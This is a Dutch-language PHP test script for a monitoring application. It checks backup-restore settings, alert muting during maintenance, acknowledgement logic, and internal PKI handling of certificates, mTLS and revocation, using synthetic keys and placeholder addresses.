section('Toegang per server');
ok(!in_array('stealth\_%', Reserve::LOCAL_SETTINGS, true) && in_array('le\_%', Reserve::LOCAL_SETTINGS, true) && in_array('trusted\_networks', Reserve::LOCAL_SETTINGS, true),
    'Standby-sync: Beheer van buiten volgt de Active; certificaten, https en lokale netwerken blijven van de Standby');
$taKeep = [];
foreach (['admin_url', 'reserve_role', 'trusted_networks', 'https_only', 'le_state', 'cert_admin', 'stealth_ui'] as $k) {
    $taKeep[$k] = setting($k, '');
}
save_setting('admin_url', 'https://hoofd.voorbeeld.nl');
save_setting('reserve_role', '');
save_setting('stealth_ui', '0');
$taBkOld = $GLOBALS['sm_config']['backup_dir'] ?? null;
$GLOBALS['sm_config']['backup_dir'] = sys_get_temp_dir() . '/rzmon-ci-ta-' . getmypid();   // eigen map (in CI bestaat de standaardmap niet)
@mkdir($GLOBALS['sm_config']['backup_dir'], 0700, true);
$taBk = Backup::create('manual', false, true);
save_setting('admin_url', 'https://standby.voorbeeld.nl:9444');
save_setting('reserve_role', 'reserve');
save_setting('trusted_networks', "192.168.0.0/16\n203.0.113.7");
save_setting('stealth_ui', '1');
ok(Backup::ownAccess() && in_array('admin\_url', Backup::keepOnRestore(), true) && Backup::keepOnRestore(true) === ['backup\_%'], 'ingerichte server: eigen toegang blijft, tenzij je hem bewust overneemt');
$taPath = $taBk['ok'] ? Backup::path((string) $taBk['file']) : null;
$taR = $taPath ? Backup::restore($taPath, null, false, Backup::keepOnRestore()) : ['ok' => false];
ok($taR['ok'] && setting('admin_url', '') === 'https://standby.voorbeeld.nl:9444' && setting('reserve_role', '') === 'reserve'
    && str_contains((string) setting('trusted_networks', ''), '203.0.113.7') && setting('stealth_ui', '') === '0',
    'back-up terugzetten: beheeradres, Standby-rol en lokale netwerken blijven; de rest komt uit de back-up'
    . ($taR['ok'] ? '' : ' [' . ($taBk['ok'] ? (string) ($taR['error'] ?? '?') : 'back-up maken: ' . (string) ($taBk['error'] ?? '?')) . ']'));
$taR2 = $taPath ? Backup::restore($taPath, null, false, Backup::keepOnRestore(true)) : ['ok' => false];
ok($taR2['ok'] && setting('admin_url', '') === 'https://hoofd.voorbeeld.nl' && setting('reserve_role', 'x') === '', 'met "toch de toegang overnemen" (verhuizing): alles uit de back-up');
foreach ($taKeep as $k => $v) {
    save_setting($k, (string) $v);
}
if ($taPath) {
    @unlink($taPath);
}
@rmdir((string) $GLOBALS['sm_config']['backup_dir']);
$GLOBALS['sm_config']['backup_dir'] = $taBkOld;

section('Stil tijdens onderhoud');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-onderhoud', '10.0.0.88', 'agent')");
$mqH = (int) db()->lastInsertId();
$mqTn = setting('trusted_networks', '');
save_setting('trusted_networks', '');
ok(!MaintQuiet::hold($mqH, '', 'logs'), 'zonder onderhoud: gewoon een push');
q('UPDATE hosts SET maintenance_until = NOW() + INTERVAL 1 HOUR WHERE id = ?', [$mqH]);
$mqI = static fn(string $type, ?string $ip) => ['id' => 0, 'host_id' => $mqH, 'type' => $type, 'ip' => $ip, 'title' => 'x', 'detail' => '', 'status' => 'open', 'severity' => 2, 'created_at' => now(), 'mode' => 'b'];
ok(MaintQuiet::incident($mqI('sudo', null)) && MaintQuiet::incident($mqI('ssh_login', '192.168.1.5')), 'in onderhoud: sudo en een login uit je eigen netwerk zonder push');
ok(!MaintQuiet::incident($mqI('ssh_login', '203.0.113.9')) && !MaintQuiet::incident($mqI('ransom', null)), 'in onderhoud: iets van buiten en ransomware wel een push');
ok(MaintQuiet::hold($mqH, null, 'logs') && !MaintQuiet::hold($mqH, '198.51.100.3', 'logs') && MaintQuiet::hold($mqH, '10.1.1.1', 'login'), 'logregels en logins: van buiten wel, van binnen niet');
$mqC = array_values(array_filter(MaintQuiet::current(), static fn($x) => $x['host_id'] === $mqH))[0] ?? null;
ok($mqC !== null && $mqC['ids'] === 2 && $mqC['logs'] === 1 && $mqC['login'] === 1, 'de IDS-pagina toont wat er stil gehouden wordt');
$mqS = MaintQuiet::summary('ci-onderhoud', 2, 1, 0);
ok($mqS !== null && str_contains($mqS[0], 'ci-onderhoud') && MaintQuiet::summary('x', 0, 0, 0) === null, 'samenvatting alleen als er iets stil gehouden is');
MaintQuiet::cron();
ok(AgentData::get($mqH, 'maint_muted') !== null, 'tijdens het onderhoud nog geen samenvatting');
q('UPDATE hosts SET maintenance_until = NOW() - INTERVAL 1 MINUTE WHERE id = ?', [$mqH]);
$mqA = (int) q('SELECT COUNT(*) FROM alerts')->fetchColumn();
MaintQuiet::cron();
ok(AgentData::get($mqH, 'maint_muted') === null && (int) q('SELECT COUNT(*) FROM alerts')->fetchColumn() === $mqA + 1, 'onderhoud voorbij: één samenvatting, tellers weg');
save_setting('trusted_networks', (string) $mqTn);
q('DELETE FROM hosts WHERE id = ?', [$mqH]);

section('Bevestigd: server groen, erger = vervalt');
ok(Monitor::worsened(STATUS_WARN, STATUS_WARN, STATUS_CRIT) && Monitor::worsened(STATUS_UNKNOWN, STATUS_UNKNOWN, STATUS_WARN), 'erger dan bij het bevestigen: de bevestiging vervalt');
ok(!Monitor::worsened(STATUS_CRIT, STATUS_UNKNOWN, STATUS_CRIT) && !Monitor::worsened(STATUS_WARN, STATUS_UNKNOWN, STATUS_WARN), 'agent even stil en dezelfde storing terug: bevestiging blijft');
ok(!Monitor::worsened(STATUS_CRIT, STATUS_CRIT, STATUS_WARN) && !Monitor::worsened(STATUS_WARN, STATUS_WARN, STATUS_OK), 'beter of OK: niet erger');
ok(Monitor::worsened(null, STATUS_WARN, STATUS_CRIT) && !Monitor::worsened(null, STATUS_UNKNOWN, STATUS_CRIT), 'oude bevestiging zonder status: vergelijkt met de vorige status, niet vanaf onbekend');
$akH = [['id' => 1, 'name' => 'a', 'mode' => 'remote', 'agent_seen' => null]];
$akC = static fn(int $st, ?string $ack) => ['id' => 7, 'host_id' => 1, 'name' => 'dom', 'type' => 'domain', 'status' => $st, 'reverse_ok' => null, 'acked_at' => $ack,
    'problem_since' => now(), 'flapping_since' => null, 'suppressed_by' => null, 'in_maint' => false];
$akR = Health::compute($akH, [$akC(STATUS_CRIT, now()), $akC(STATUS_OK, null)]);
ok($akR['state'] === 'ok' && $akR['score'] === 100 && $akR['counts']['acknowledged'] === 1 && $akR['counts']['critical'] === 1 && $akR['open_problems'] === 0,
    'gezondheid: alleen een bevestigde critical = alles in orde (de check telt wel als critical)');
ok(Health::compute($akH, [$akC(STATUS_CRIT, null)])['state'] === 'outage' && Health::compute($akH, [$akC(STATUS_WARN, null), $akC(STATUS_CRIT, now())])['state'] === 'attention',
    'gezondheid: een open probleem telt gewoon');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-ack', '127.0.0.1', 'remote')");
$akHost = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, name, type, target, status, problem_since) VALUES (?, 'ci-ack-check', 'ping', '127.0.0.1', 1, NOW())", [$akHost]);
$akId = (int) q('SELECT id FROM checks WHERE host_id = ?', [$akHost])->fetchColumn();
ok(Monitor::acknowledge($akId, 'ci') && (int) q('SELECT ack_status FROM checks WHERE id = ?', [$akId])->fetchColumn() === STATUS_WARN, 'bevestigen bewaart de status van dat moment');
q('DELETE FROM alerts WHERE check_id = ?', [$akId]);
q('DELETE FROM hosts WHERE id = ?', [$akHost]);

section('RzPKI: root, aanvragen, agents en mTLS');
$pkCnf = tempnam(sys_get_temp_dir(), 'pkcnf');
file_put_contents($pkCnf, "[req]\ndistinguished_name = dn\n[dn]\n[ca]\nbasicConstraints = critical, CA:TRUE\nkeyUsage = critical, keyCertSign, cRLSign\n"
    . "[srv]\nbasicConstraints = CA:FALSE\nextendedKeyUsage = serverAuth, clientAuth\nsubjectAltName = IP:192.0.2.10\n[cli]\nbasicConstraints = CA:FALSE\nextendedKeyUsage = clientAuth\n");
$pkKey = static fn() => openssl_pkey_new(['private_key_type' => OPENSSL_KEYTYPE_EC, 'curve_name' => 'prime256v1']);
$pkSign = static function ($csr, $caCrt, $caKey, string $ext) use ($pkCnf): string {
    $x = openssl_csr_sign($csr, $caCrt, $caKey, 30, ['config' => $pkCnf, 'x509_extensions' => $ext, 'digest_alg' => 'sha256'], random_int(1, PHP_INT_MAX));
    openssl_x509_export($x, $o);
    return $o;
};
$rKey = $pkKey();
$rootPem = $pkSign(openssl_csr_new(['commonName' => 'CI Root'], $rKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), null, $rKey, 'ca');
$iKey = $pkKey();
$interPem = $pkSign(openssl_csr_new(['commonName' => 'CI Inter'], $iKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), $rootPem, $rKey, 'ca');
$pkOld = [];
foreach (['pki_url', 'pki_token', 'pki_root', 'pki_state', 'pki_mtls', 'pki_agent_ca', 'pki_fallback', 'pki_server', 'pki_revoke', 'pki_revoke_q', 'pki_revoke_log',
    'pki_revoke_pause', 'pki_revoke_err', 'pki_crl', 'reserve_cert_pin'] as $k) {
    $pkOld[$k] = setting($k, null);
}
$r = Pki::checkRoot($rootPem);
ok($r['fp'] === Pki::fp($rootPem) && strlen($r['fp']) === 64, 'root: vingerafdruk (SHA-256)');
$thrown = static function (callable $f): bool {
    try {
        $f();
    } catch (InvalidArgumentException) {
        return true;
    }
    return false;
};
ok($thrown(static fn() => Pki::checkRoot($interPem)) && $thrown(static fn() => Pki::checkRoot($rootPem . $interPem)), 'root: tussencertificaat of twee certificaten worden geweigerd');
$sv = Pki::save(['url' => 'https://pki.ci.lan', 'token' => 'rzp_' . str_repeat('a', 30), 'root' => $rootPem], 'ci');
ok(!empty($sv['confirm']) && $sv['confirm']['fp'] === $r['fp'] && Pki::root() === '', 'root: eerst de vingerafdruk laten bevestigen');
$sv = Pki::save(['root' => $rootPem, 'root_fp' => $r['fp']], 'ci');
ok($sv['ok'] && Pki::rootFp() === $r['fp'] && Pki::on(), 'root: opgeslagen na bevestigen; koppeling compleet');
// 1.422.0: de root als bestand: PEM, DER (.cer) of een bundel met de keten (de root eruit gehaald)
$pkDer = base64_decode((string) preg_replace('/-----[A-Z ]+-----|\s/', '', $rootPem));
ok(Pki::fp(Pki::rootFromUpload(base64_encode($rootPem))) === $r['fp'] && Pki::fp(Pki::rootFromUpload(base64_encode($pkDer))) === $r['fp']
    && Pki::fp(Pki::rootFromUpload(base64_encode($interPem . "\n" . $rootPem))) === $r['fp'], 'root uploaden: PEM, DER en een bundel met de keten');
ok($thrown(static fn() => Pki::rootFromUpload(base64_encode($interPem . $interPem))) && $thrown(static fn() => Pki::rootFromUpload('!!'))
    && $thrown(static fn() => Pki::checkRoot(Pki::rootFromUpload(base64_encode('rommel')))), 'root uploaden: geen root, kapot of rommel geweigerd');
// 1.425.2: "het certificaat van de agents is (niet) van RzPKI" allebei maar 5 minuten bewaren, en meteen opnieuw na een wissel
save_setting('pki_state', (string) json_encode(['own_ok' => true, 'own_at' => time() - 200]));
$pkOwn1 = Pki::ownIsPki() && (int) Pki::state()['own_at'] < time() - 100;
save_setting('pki_state', (string) json_encode(['own_ok' => true, 'own_at' => time() - 400]));
Pki::ownIsPki();
$pkOwn2 = (int) Pki::state()['own_at'] >= time() - 5;
save_setting('pki_state', (string) json_encode(['own_ok' => false, 'own_at' => time() - 400]));
Pki::ownIsPki();
$pkOwn3 = (int) Pki::state()['own_at'] >= time() - 5;
save_setting('pki_state', (string) json_encode(['own_ok' => true, 'own_at' => time() - 10]));
Pki::forgetOwn();
ok($pkOwn1 && $pkOwn2 && $pkOwn3 && !isset(Pki::state()['own_at']) && Pki::state()['own_ok'] === true,
    'na het wisselen: binnen 5 minuten opnieuw kijken welk certificaat de agents zien ("ja" én "nee"), en meteen na een nieuw certificaat');
// 1.424.1: per agent hoe hij het adres controleert (alleen wat al bekend is, geen verbinding)
$pkTrust = setting('url_trust', '');
save_setting('url_trust', (string) json_encode(['https://le.ci.lan' => ['kind' => 'ca', 'at' => time()], 'https://own.ci.lan' => ['kind' => 'own', 'at' => time()]]));
ok(Pki::via('https://le.ci.lan/') === 'ca' && Pki::via('https://own.ci.lan') === 'own' && Pki::via('http://x.ci.lan') === 'http'
    && Pki::via('https://nieuw.ci.lan') === '' && Pki::via('') === '', 'RzPKI-overzicht: publiek certificaat, eigen, http of onbekend per agentadres');
save_setting('url_trust', (string) $pkTrust);
ok(!Pki::save(['url' => 'http://pki.ci.lan'], 'ci')['ok'] && !Pki::save(['token' => 'geheim'], 'ci')['ok'], 'adres moet https zijn, token begint met rzp_');
ok(SettingsMeta::isSecret('pki_token'), 'de token is een geheim (niet naar de browser of de export)');
save_setting('pki_state', (string) json_encode(['inter' => $interPem]));
[$kp, $csr] = Pki::keyAndCsr('rzsense.ci', ['rzsense.ci', '192.0.2.10']);
$csrSubj = openssl_csr_get_subject($csr, false);
ok(($csrSubj['commonName'] ?? '') === 'rzsense.ci' && Pki::pin($csr) === Pki::pin($kp) && Pki::pin($csr) !== '', 'aanvraag: naam en sleutel kloppen');
$leaf = $pkSign($csr, $interPem, $iKey, 'srv');
ok(Pki::verify($leaf, $interPem, false, X509_PURPOSE_SSL_SERVER) === null, 'servercertificaat van RzPKI: goedgekeurd via het tussencertificaat');
$oKey = $pkKey();
$other = $pkSign(openssl_csr_new(['commonName' => 'x'], $oKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), null, $oKey, 'srv');
ok(Pki::verify($other, '') !== null, 'zelf ondertekend certificaat: afgekeurd');
save_setting('pki_fallback', '1');
ok(Pki::caSpec('sha256//AAA') === 'ca:' . $r['fp'] . ';sha256//AAA', 'controle voor de agents: root met terugval');
save_setting('pki_fallback', '0');
ok(Pki::caSpec('sha256//AAA') === 'ca:' . $r['fp'], 'zonder terugval: alleen de root');
$ap = "<VirtualHost *:443>\n    SSLEngine on\n    SSLCertificateFile /a.crt\n    SSLCertificateKeyFile /a.key\n</VirtualHost>\n";
$ap2 = (string) Pki::apacheBlock($ap, '/etc/pki/rzsense/rzpki-ca.pem');
ok(str_contains($ap2, "    SSLVerifyClient optional\n") && str_contains($ap2, 'SetEnv RZ_PKI 1') && Pki::apacheBlock($ap2, '/etc/pki/rzsense/rzpki-ca.pem') === $ap2
    && Pki::apacheBlock($ap2, null) === $ap && Pki::apacheBlock("<VirtualHost *:80>\n</VirtualHost>\n", '/x') === null, 'Apache: blok erin, één keer, en er weer uit');
// Agent: sleutel, aanvraag, certificaat
save_setting('pki_mtls', 'measure');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-pki', '192.0.2.20', 'agent')");
$pkH = q('SELECT * FROM hosts WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
$pkId = (int) $pkH['id'];
$resp = Pki::fromAgent($pkH, ['pki' => ['v' => 1, 'ca' => 'none', 'ca_fp' => '', 'cert_fp' => '', 'key' => '', 'csr' => '']], true);
ok(($resp['pki_ca'] ?? '') === Pki::root() && ($resp['pki_want']['cn'] ?? '') === 'rzsense-agent-' . $pkId, 'agent zonder certificaat: krijgt de root en het verzoek om een sleutel');
ok(Pki::fromAgent($pkH, ['pki' => ['v' => 1]], false) === [], 'onversleuteld: niets');
$aKey = $pkKey();
openssl_csr_export(openssl_csr_new(['commonName' => 'rzsense-agent-' . $pkId], $aKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), $aCsr);
openssl_csr_export(openssl_csr_new(['commonName' => 'rzsense-agent-999'], $aKey, ['config' => $pkCnf, 'digest_alg' => 'sha256']), $badCsr);
$aPin = Pki::pin($aCsr);
ok(Pki::takeCsr($pkH, $badCsr, $aPin, []) === 'naam' && Pki::takeCsr($pkH, $aCsr, 'X' . substr($aPin, 1), []) === 'sleutel', 'aanvraag met een andere naam of sleutel: geweigerd');
$resp = Pki::fromAgent($pkH, ['pki' => ['v' => 1, 'ca' => 'ok', 'ca_fp' => $r['fp'], 'cert_fp' => '', 'key' => $aPin, 'csr' => $aCsr]], true);
ok(!isset($resp['pki_ca']) && !isset($resp['pki_want']) && (AgentData::get($pkId, 'pki_csr')['pin'] ?? '') === $aPin, 'aanvraag van de agent staat klaar voor RzPKI');
$GLOBALS['pki_api_fake'] = static function (string $m, string $path, ?array $body) use ($interPem, $iKey, $pkSign): array {
    $crt = $pkSign((string) $body['csr'], $interPem, $iKey, 'cli');
    return ['code' => 201, 'data' => ['id' => 5, 'status' => 'issued', 'certificate' => $crt, 'chain' => $interPem], 'error' => ''];
};
Pki::agentCron();
$pkC = AgentData::get($pkId, 'pki_cert') ?? [];
ok(($pkC['issued']['pin'] ?? '') === $aPin && count($pkC['certs'] ?? []) === 1 && AgentData::raw($pkId, 'pki_csr') === null, 'RzPKI gaf het certificaat: bewaard bij de server');
$resp = Pki::fromAgent($pkH, ['pki' => ['v' => 1, 'ca' => 'ok', 'ca_fp' => $r['fp'], 'cert_fp' => '', 'key' => $aPin, 'csr' => $aCsr]], true);
ok(str_starts_with((string) ($resp['pki_cert'] ?? ''), '-----BEGIN CERTIFICATE-----'), 'de agent krijgt het certificaat bij het volgende rapport');
$cFp = (string) $pkC['issued']['fp'];
$resp = Pki::fromAgent($pkH, ['pki' => ['v' => 1, 'ca' => 'ok', 'ca_fp' => $r['fp'], 'cert_fp' => $cFp, 'key' => '', 'csr' => '']], true);
ok($resp === [], 'geïnstalleerd: niets meer te sturen');
// mTLS
$srv = ['RZ_PKI' => '1', 'SSL_CLIENT_VERIFY' => 'SUCCESS', 'SSL_CLIENT_CERT' => rawurlencode((string) $pkC['issued']['pem'])];
ok(Pki::mtls($pkH, $srv) === null && (AgentData::get($pkId, 'pki_mtls')['r'] ?? '') === 'ok', 'mTLS meten: het juiste certificaat (ook zoals nginx het doorgeeft)');
save_setting('pki_mtls', 'enforce');
save_setting('pki_state', (string) json_encode(Pki::state() + ['web' => ['state' => 'ok']]));
ok(Pki::mtls($pkH, ['RZ_PKI' => '1', 'SSL_CLIENT_VERIFY' => 'NONE']) !== null, 'mTLS controleren: zonder certificaat geweigerd');
ok(Pki::mtls($pkH, ['RZ_PKI' => '1', 'SSL_CLIENT_VERIFY' => 'SUCCESS', 'SSL_CLIENT_CERT' => $other]) !== null, 'mTLS controleren: certificaat van iets anders geweigerd');
ok(Pki::mtls($pkH, $srv) === null && Pki::mtls($pkH, ['SSL_CLIENT_VERIFY' => 'NONE']) === null, 'mTLS controleren: goed certificaat, of niet via de poort van het eigen certificaat: door');
save_setting('pki_crl', (string) json_encode(['serials' => ['abc', PkiRevoke::serialOf((string) $pkC['issued']['pem'])], 'next' => time() - 60, 'ok_at' => time() - 90000]));
ok(PkiRevoke::isRevoked(PkiRevoke::serialOf((string) $pkC['issued']['pem'])) && Pki::mtls($pkH, $srv) === t('clientcertificaat is ingetrokken in RzPKI')
    && (AgentData::get($pkId, 'pki_mtls')['r'] ?? '') === 'revoked', 'mTLS controleren: ingetrokken in RzPKI (ook met een oudere CRL) geweigerd');
save_setting('pki_crl', '');
ok(Pki::mtls($pkH, $srv) === null && !PkiRevoke::isRevoked(''), 'mTLS: zonder CRL weer door');
q("DELETE FROM agent_data WHERE host_id = ? AND metric = 'pki'", [$pkId]);
ok(Pki::mtls($pkH, ['RZ_PKI' => '1', 'SSL_CLIENT_VERIFY' => 'NONE']) === null, 'mTLS controleren: pas als de agent het certificaat heeft (geen buitensluiten)');
// 1.425.3: staat het blok echt nog in de webserver? Zo niet, dan opnieuw instellen (ook als RzSense dacht dat het klopte)
$pkWf = (string) tempnam(sys_get_temp_dir(), 'rzweb');
$GLOBALS['pki_web_file'] = $pkWf;
$pkSt = Pki::state();
file_put_contents($pkWf, "<VirtualHost *:443>\n    SSLCertificateKeyFile /x.key\n    # RzSense RzPKI begin (niet zelf wijzigen)\n    # RzSense RzPKI einde\n</VirtualHost>\n");
save_setting('pki_state', (string) json_encode(['web' => ['state' => 'ok', 'hash' => Pki::webHash(), 'at' => time(), 'chk' => 0]] + $pkSt));
$pkW1 = Pki::webPresent() === true && Pki::webCron() === null && (Pki::state()['web']['state'] ?? '') === 'ok' && (int) (Pki::state()['web']['chk'] ?? 0) >= time() - 5;
file_put_contents($pkWf, "<VirtualHost *:443>\n    SSLCertificateKeyFile /x.key\n</VirtualHost>\n");
$pkW2 = Pki::webPresent() === false && Pki::webCron() === null && (Pki::state()['web']['state'] ?? '') === 'ok';   // net nagekeken: pas over 10 minuten weer
save_setting('pki_state', (string) json_encode(['web' => ['state' => 'ok', 'hash' => Pki::webHash(), 'at' => time(), 'chk' => time() - 700]] + $pkSt));
if (!rz_container()) {
    Pki::webCron();
}
$pkW3 = rz_container() || (Pki::state()['web']['state'] ?? '') !== 'ok';
$GLOBALS['pki_web_file'] = $pkWf . '-weg';
$pkW4 = Pki::webPresent() === null;
unset($GLOBALS['pki_web_file']);
@unlink($pkWf);
save_setting('pki_state', (string) json_encode($pkSt));
ok($pkW1 && $pkW2 && $pkW3 && $pkW4, 'webserver: elke 10 minuten nakijken of het blok er echt staat, en opnieuw instellen als het weg is (onleesbaar: niets doen)');
// Servercertificaat: aanvragen, als eigen certificaat neerzetten, vernieuwen na 2/3
$pkDir = sys_get_temp_dir() . '/rzpki-ci-' . bin2hex(random_bytes(4));
$GLOBALS['sm_config']['certs_dir'] = "$pkDir/certs";
$GLOBALS['sm_config']['pki_dir'] = "$pkDir/pki";
$pkAgentsOld = setting('cert_agents', 'own');
save_setting('pki_server', '1');
save_setting('pki_state', (string) json_encode(['inter' => $interPem]));
$GLOBALS['pki_api_fake'] = static function (string $m, string $path, ?array $body) use ($interPem, $iKey, $pkSign): array {
    return ['code' => 201, 'data' => ['id' => 6, 'status' => 'issued', 'certificate' => $pkSign((string) $body['csr'], $interPem, $iKey, 'srv'), 'chain' => $interPem], 'error' => ''];
};
Pki::serverCron(true);
$pkSv = Pki::state()['server'] ?? [];
$pkRow = !empty($pkSv['cert']) ? Certs::row((int) $pkSv['cert']) : null;
ok($pkRow && str_starts_with((string) $pkRow['label'], 'RzPKI') && $pkRow['state'] === 'ready' && !is_file("$pkDir/pki/server.key"), 'servercertificaat: ontvangen, neergezet als eigen certificaat, wachtende sleutel weg');
ok(Pki::serverNeed(null) === 'nieuw' && Pki::serverNeed(['not_before' => date('Y-m-d H:i:s', time() - 70 * 86400), 'not_after' => date('Y-m-d H:i:s', time() + 30 * 86400), 'names' => '[]']) === 'vernieuwen',
    'servercertificaat: nieuw als er geen is, vernieuwen na 2/3 van de looptijd');
// 1.423.2: IPv6 voluit in het certificaat (fddb:…:0:0:0:1) = dezelfde naam als verkort; geen nieuw certificaat elke ronde
$pkFresh = ['not_before' => date('Y-m-d H:i:s', time() - 86400), 'not_after' => date('Y-m-d H:i:s', time() + 59 * 86400)];
$pkNames = array_map(static function (string $n): string {
    $b = filter_var($n, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6) ? inet_pton($n) : false;
    return $b !== false ? strtoupper(implode(':', array_map(static fn($h) => dechex(hexdec($h)), str_split(bin2hex($b), 4)))) : strtoupper($n);
}, Pki::serverNames());
ok(Pki::normName('FDDB:9066:71B7:F0A7:0:0:0:1') === 'fddb:9066:71b7:f0a7::1' && Pki::serverNeed($pkFresh + ['names' => json_encode($pkNames)]) === null
    && Pki::serverNeed($pkFresh + ['names' => '[]']) === (Pki::serverNames() ? 'namen' : null), 'servercertificaat: IPv6 voluit of verkort is dezelfde naam (geen nieuw certificaat elke ronde)');
// 1.424.0: ongebruikte certificaten opruimen; het servercertificaat van RzPKI (nog te koppelen) en gekoppelde blijven
$pkExtra = Certs::upload(['label' => 'CI ongebruikt', 'pem' => $leaf . $interPem, 'key' => $kp], 'ci');
$pkUnused = array_column(Certs::unused(), 'id');
$pkClean = Certs::via() !== 'helper' ? Certs::cleanup('ci') : ['n' => 0];
ok(in_array((int) ($pkExtra['id'] ?? 0), $pkUnused, true) && $pkRow && !in_array((int) $pkRow['id'], $pkUnused, true)
    && ($pkClean['n'] ?? 0) >= 1 && Certs::row((int) ($pkExtra['id'] ?? 0)) === null && Certs::row((int) $pkRow['id']) !== null,
    'ongebruikte certificaten opruimen: weg, het servercertificaat van RzPKI blijft');
// 1.426.0: het certificaat van RzPKI voor de agents: herkennen, vernieuwen alleen bij RzPKI, 7 dagen voor het einde terug
$pkAg = setting('cert_agents', 'own');
save_setting('cert_agents', 'up:' . (int) ($pkRow['id'] ?? 0));
$pkTo = (int) strtotime((string) ($pkRow['not_after'] ?? ''));
$pkInfo = Certs::pkiInfo();
ok(Pki::agentsRow() !== null && (int) ($pkInfo['id'] ?? 0) === (int) ($pkRow['id'] ?? -1) && ($pkInfo['fallback_at'] ?? 0) === $pkTo - 7 * 86400
    && ($pkInfo['renew_at'] ?? 0) < $pkTo && Certs::overview()['pki'] !== null, 'RzPKI-certificaat voor de agents herkend, met wanneer het vernieuwd wordt en wanneer de terugval komt');
// 1.427.0: wie welk certificaat gebruikt (routes per agent, Standby, root, mTLS)
$pkUse = Certs::usage();
ok(is_array($pkUse['routes']) && array_diff(array_column($pkUse['routes'], 'via'), ['own', 'ca', 'http', 'relay', 'other']) === []
    && in_array($pkH['name'] ?? '', array_column($pkUse['routes'], 'name'), true) && ($pkUse['root']['fp'] ?? '') === Pki::rootFp(),
    'certificaten: per agent de route (IP-adres, proxy, http, relay), en de root van RzPKI');
ok(Pki::fallbackCron($pkTo - 30 * 86400) === null && setting('cert_agents', '') === 'up:' . (int) ($pkRow['id'] ?? 0), 'terugval: niet zolang het nog meer dan 7 dagen geldig is');
$pkS = Pki::state();
$pkS['server'] = ['req' => 99] + (array) ($pkS['server'] ?? []);
save_setting('pki_state', (string) json_encode($pkS));
$pkRn1 = Pki::renewNow('ci');
save_setting('pki_server', '0');
$pkRn2 = Pki::renewNow('ci');
save_setting('pki_server', '1');
unset($pkS['server']['req']);
save_setting('pki_state', (string) json_encode($pkS));
ok(empty($pkRn1['ok']) && empty($pkRn2['ok']) && setting('cert_agents', '') === 'up:' . (int) ($pkRow['id'] ?? 0),
    'vernieuwen bij RzPKI: niet als er al een aanvraag wacht of RzPKI uit staat, en nooit terug naar het zelfgemaakte certificaat');
if (Certs::via() !== 'helper') {
    $pkFb = Pki::fallbackCron($pkTo - 3 * 86400);
    ok($pkFb !== null && setting('cert_agents', '') === 'own' && (int) (Pki::state()['server']['fb_at'] ?? 0) === $pkTo - 3 * 86400
        && Pki::fallbackCron($pkTo - 3 * 86400 + 60) === null, 'terugval: 7 dagen voor het einde zonder nieuw certificaat terug naar het zelfgemaakte, één keer');
}
save_setting('cert_agents', (string) $pkAg);
$GLOBALS['pki_api_fake'] = static fn() => ['code' => 201, 'data' => ['id' => 7, 'status' => 'pending'], 'error' => ''];
$pkS = Pki::state();
$pkS['server'] = ['old' => []];
save_setting('pki_state', (string) json_encode($pkS));
Pki::serverCron(true);
ok((int) (Pki::state()['server']['req'] ?? 0) === 7 && is_file("$pkDir/pki/server.key") && (fileperms("$pkDir/pki/server.key") & 0777) === 0600, 'wacht op goedkeuring in RzPKI: de sleutel wacht (alleen voor RzSense leesbaar)');
// 1.425.0: ongebruikte certificaten die RzSense zelf aanvroeg intrekken in RzPKI
foreach (['pki_revoke_q', 'pki_revoke_log', 'pki_revoke_err'] as $k) {
    save_setting($k, '');
}
save_setting('pki_revoke_pause', '0');
save_setting('pki_revoke', '0');
$rvCalls = [];
$rvCode = 200;
$GLOBALS['pki_api_fake'] = static function (string $m, string $path, ?array $body) use (&$rvCalls, &$rvCode): array {
    $rvCalls[] = [$m, $path, $body];
    return ['code' => $rvCode, 'data' => $rvCode === 200 ? ['status' => 'revoked'] : [], 'error' => $rvCode === 200 ? '' : "HTTP $rvCode"];
};
ok(PkiRevoke::serial('00AbC1') === 'abc1' && PkiRevoke::serial('xyz') === '', 'intrekken: serienummer zoals RzPKI hem schrijft');
PkiRevoke::add('00AA01', 4, 'ci', time() + 86400, time());
PkiRevoke::add('aa01', 5, 'ci dubbel', time() + 86400, time());
PkiRevoke::add('bb02', 4, 'ci verlopen', time() - 10, time());
$rvQ = PkiRevoke::queue();
ok(count($rvQ) === 1 && $rvQ[0]['serial'] === 'aa01' && (int) $rvQ[0]['reason'] === 5, 'intrekken: één keer per serienummer, verlopen niet, "server verwijderd" wint');
ok(PkiRevoke::cron() === null && $rvCalls === [], 'intrekken: schakelaar uit, niets naar RzPKI');
save_setting('pki_revoke', '1');
PkiRevoke::cron();
$rvLog = json_decode((string) setting('pki_revoke_log', ''), true);
ok(count($rvCalls) === 1 && $rvCalls[0][1] === '/api/v1/certs/aa01/revoke' && $rvCalls[0][2] === ['reason' => 5] && PkiRevoke::queue() === []
    && ($rvLog[0]['st'] ?? '') === 'revoked', 'intrekken: via de API van RzPKI, uit de wachtrij en in het logboekje');
// het servercertificaat pas na 24 uur, en niet zolang de agents of de Standby het gebruiken
$rvCalls = [];
save_setting('reserve_cert_pin', 'CIPIN');
PkiRevoke::add('cc03', 4, 'ci server', time() + 30 * 86400, time() + PkiRevoke::WAIT, ['pin' => 'ANDERS']);
PkiRevoke::add('dd04', 4, 'ci Standby', time() + 30 * 86400, time(), ['pin' => 'CIPIN']);
PkiRevoke::cron();
ok($rvCalls === [] && count(PkiRevoke::queue()) === 2, 'intrekken: servercertificaat wacht 24 uur, en niet zolang de Standby het gebruikt');
PkiRevoke::cron(time() + PkiRevoke::WAIT + 60);
ok(count($rvCalls) === 1 && $rvCalls[0][1] === '/api/v1/certs/cc03/revoke', 'intrekken: na 24 uur wel');
save_setting('pki_revoke_q', '');
// zonder het recht in RzPKI: de wachtrij wacht een uur; niet gevonden: overslaan
$rvCalls = [];
$rvCode = 403;
PkiRevoke::add('ee05', 4, 'ci', time() + 86400, time());
PkiRevoke::cron();
PkiRevoke::cron();
